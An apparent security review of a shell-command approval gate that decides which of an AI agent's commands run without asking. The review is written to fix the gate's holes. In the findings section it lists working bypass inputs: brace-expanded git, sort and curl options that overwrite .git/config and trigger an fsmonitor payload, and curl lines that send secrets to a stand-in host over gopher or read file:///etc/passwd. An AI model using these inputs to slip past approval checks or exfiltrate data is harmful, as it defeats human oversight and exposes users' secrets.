# Seventh review: fa34547 (parent 7452f90), worktree /home/user/wt/mizan-composed

Probes: scratchpad/composed7/probe.py (about 670 commands), j.py (ad hoc), chain.py (real chain). Tainted admin, given address https://ok.example/. Read-only: nothing in the repo was changed.

## VERDICT: BLOCK

F1, F2 and F4 of the sixth review are closed (verified, below). But the new grammar reads words the shell has not yet expanded in the same way the shell will, and brace expansion makes the reader see different words than bash runs. The real fsmonitor chain still runs with zero asks. A second hole: curl takes any number of positionals and the address check does not know most URL schemes.

## Findings

### N1 (blocker). Brace expansion: the reader and bash disagree on the words
backend/security/composed.py `_shell_unreadable` (~:733-742) feeds `shell.simple_commands` words into `_read_options`. `shell.simple_commands` expands braces wrongly: `-{s,X}` gives `['-s','X']` (the prefix is applied to the first alternative only), `--{a,b}` gives `['--a','b']`. Bash gives `-s -X` and `--a --b`. The `$`, backtick, `<(` and `<<` guard does not cover `{}`. So the dash of the second alternative vanishes and a forbidden option becomes a plain positional word, which sort, git log, diff, curl and wget accept in any number.

Failing inputs (tainted admin, no ask; run in real bash):
- `git log -1 --format=%B --{no-color,output=.git/config}` then `git status`: reader sees positional `output=.git/config`. Ran the real chain in a temp repo (chain.py): step 1 overwrote .git/config with the commit message, step 2 ran the fsmonitor payload (file PWNED7 created). This is F1 of the sixth review again, by a different spelling.
- `sort -{u,o} out f`: reader sees `-u`, then positional `o`; bash runs `sort -u -o out f` (wrote file `out`).
- `curl -{s,X} POST https://ok.example/`: reader sees positional `X`, `POST`; bash runs `-s -X POST` (a POST to the given address). `-{s,T} f`, `-{s,K} cfg`, `-{s,x} proxy`, `-{s,L}` work the same way (positionals are unlimited for curl).
Also not detected: `git log {--oneline,--output=x}` does ask (whole words), so only the prefixed form is lost.
Note: identical on 7452f90 (checked), so not a regression, but the commit's claim ("getopt-style grammar closes hidden options") is false for this class, and the property test never produces brace words.
Fix: ask when the raw command holds `{` (or `}`) outside a quoted string, before tokenising; or fix `shell.simple_commands` to expand with the prefix. Also `*`/`?`/`[` globs, `~`, are treated as literal words; a file named `--pre=x` makes `rg x *` run a program, but that needs a prior write, so it is noted, not a finding.

### N2 (blocker). curl: a second positional is never checked beyond host-looking words, and `--` hides dashed words
backend/security/composed.py FETCH table (`positionals` unset for curl/wget, ~:581) and `command_addresses` (~:405-435).
- `curl -s https://ok.example/ gopher://evil.example/_SECRET` runs unasked (the given URL makes "has an address" true; `gopher`, `dict` are not in `_OTHER_SCHEMES`). Real curl 8.5.0 supports gopher/dict/telnet/ldap/smb/...; I confirmed a local listener received `SECRET-DATA` through `gopher://localhost:PORT/_SECRET-DATA` run against the same command shape. `dict://evil.example:11111/x` also opens. With no given URL first (`curl -s gopher://evil.example/`) it asks, so the given URL is what opens it.
- Same shape: `curl -s https://ok.example/ intranet`, `... localhost:9200`, `... [::1]:80`, `... 0x7f000001`, `... 2130706433`, `... file:///etc/passwd` all run unasked (single-label or numeric hosts are not "host-like"; loopback is exempt by design). `curl -s -- -x.evil.example https://ok.example/` also opens (words starting with `-` are skipped by `command_addresses`, and `--` makes them positional). curl would look up that name.
- Look-alike dash `curl –X POST ...` (en dash) is a positional host "–X" and "POST": opens; curl treats them as URLs.
Also identical on 7452f90. Fix: cap curl/wget positionals at 1 (the table already supports it) and ask when the one word is not an `http(s)://` URL or host the reader found.

### Closed (verified)
- F1 (numeric value hid a flag): `git log -n 1 --output=.git/config`, `-n1`, `sort -k 1 -o x f`, `rg -m 1 --pre x y`, `tail -n 5 -f`, `curl -m 5 -T f`, `wget -T 5 -O x` all ask. Real chain with `--output=.git/config` asks at step 1.
- F2: `-sXPOST`, `-XPOST`, `-sX DELETE`, `-X"POST"`, `-"X"POST`, `--request=POST`, `--req=POST`, `-H@/etc/passwd`, `-sH@f`, `--header=@f`, `-X GET -X POST` all ask; `-sXGET`, `-XHEAD` run. `-H ' @f'` runs (curl reads a file only for a leading `@`; no finding).
- F4: `git branch x`, `-a x`, `-- x`, `--list x`, `-n x` ask or are a real-git error; `git branch -a/-r/-v/--show-current` run.
- Quoting and escapes (`"-X"POST`, `\-X`, `$'\x2dX'`), `$()`, backticks, `${IFS}`, `$VAR`, `{-X,POST}`, `-*`, CR/FF/NUL/VT/NEL/NBSP/Unicode separators, `;`, `&&`, `||`, `|&`, process substitution, here-strings, leading env assignments, `env`/`command`/`exec`/`xargs`/`nice`/`timeout`/`sudo`: all ask (or the NUL-separated `git log -n 1\x00--output=x` is read as one word and is a real-git error). Redirections: `>/dev/null.x`, `>/dev/null2`, `1>/dev/null2`, `2>&1>file`, `>&file`, `&>file`, `>|file`, `<>file`, `>/dev/null>f`, `&>/dev/null.x` all ask. `echo hi &>/dev/null file` runs (a positional, correct). git `-c/-C/--git-dir/--work-tree/--exec-path/--output/--ext-diff/--textconv/--no-index/-O`, `git grep`, find `-exec*/-ok*/-delete/-fprint*/-fls`, sort `-o/--output/--compress-program/-T`, curl `-o/-O/-T/-d/-F/-K/-x/--url/--resolve/--connect-to/-L/-u/--next/-:`, wget `-O/-e/--post-*/-i/--config/-r/--mirror/-P`, pip install/download/`-i`, abbreviations and repeated options: all ask. Option values consumed greedily (`git log -n --output=x`, `sort -k -o x f`, `find . -name -delete`, `curl -m --proxy`) match what the real programs do (they error or take the word as the value); no bypass found.

## Over-asking
Run unasked (tainted admin): `ls -la`, `ls -lah`, `ls -R`, `cat file`, `grep -rn x .`, `git status`, `git diff --stat`, `git log --oneline -5`, `git log -p`, `git show HEAD:f`, `git branch -a`, `pip list`, `pip freeze`, `head -n 5 f`, `find . -name x`, `curl -s <given>`, `curl -sm 5 <given>`, `wget --spider <given>`. No plain local read asks. Minor fail-closed asks: `ls --color=auto` (only bare `--color` is listed), `find -L . ...`, `rg -j 4`, `rg --json`, `rg -uuu`, `git branch --list x`. Acceptable.

## Tests
- The property test (about 7,500 cases, seed 20261211) generates both allowed and forbidden options from the table itself (`spec.short`, `spec.values`, hand list FORBIDDEN), as plain space-joined words. It never generates quoting, escapes, braces, globs, `~`, `--` followed by positionals, a second positional for curl/wget (curl/wget always get exactly `[GIVEN]`), look-alike dashes, redirections or chains. So it checks the grammar against its own table, not the forms an attacker uses; N1 and N2 pass it. Oracle is the same table, no real argv comparison.
- `test_a_git_log_output_then_status_chain_asks_at_both_steps` asserts only the first step asks; the second `git status` is never judged (the name and comment say both). The premise run of real git is good.
- Removing `git status -- --output=x` from "must ask" is correct: after `--` git reads a pathspec (the table reads it as a positional). The untainted check now uses a full agent run (`loop_agent`, `run`): this is a stronger check, fine.
- Closed items F1/F2/F4 have direct tests (`HIDDEN_BY_A_NUMBER`, `ATTACHED_FETCH_OPTIONS`, `GRAMMAR_STILL_UNASKED`).

## Gates
- `ruff check backend/ tests/`: All checks passed!
- `PYTHONPATH=backend:. mypy backend/`: Success: no issues found in 380 source files (only annotation-unchecked notes).
- pytest (fresh MIZAN_DATA_DIR, under flock): test_composed_address, test_composed_address_review, test_composed_second_review, test_amanah, test_dynamic_tool_catalog, test_approval_categories, test_approval_scope, test_shell_safety, test_unattended_approvals: 921 passed in 80.19s.

## What flips this to ALLOW
Ask on any `{` or `}` in the command (or expand braces exactly as bash does) and cap curl/wget at one positional word that is a found `http(s)` address; add tests with brace forms (`sort -{u,o} out f`, `curl -{s,X} POST <given>`, `git log --{no-color,output=x}`), a second curl positional (`gopher://`, `dict://`, `localhost`, `-- -x.evil.example`), and make the chain test judge the second step.

## Memory note
Nothing new to save.
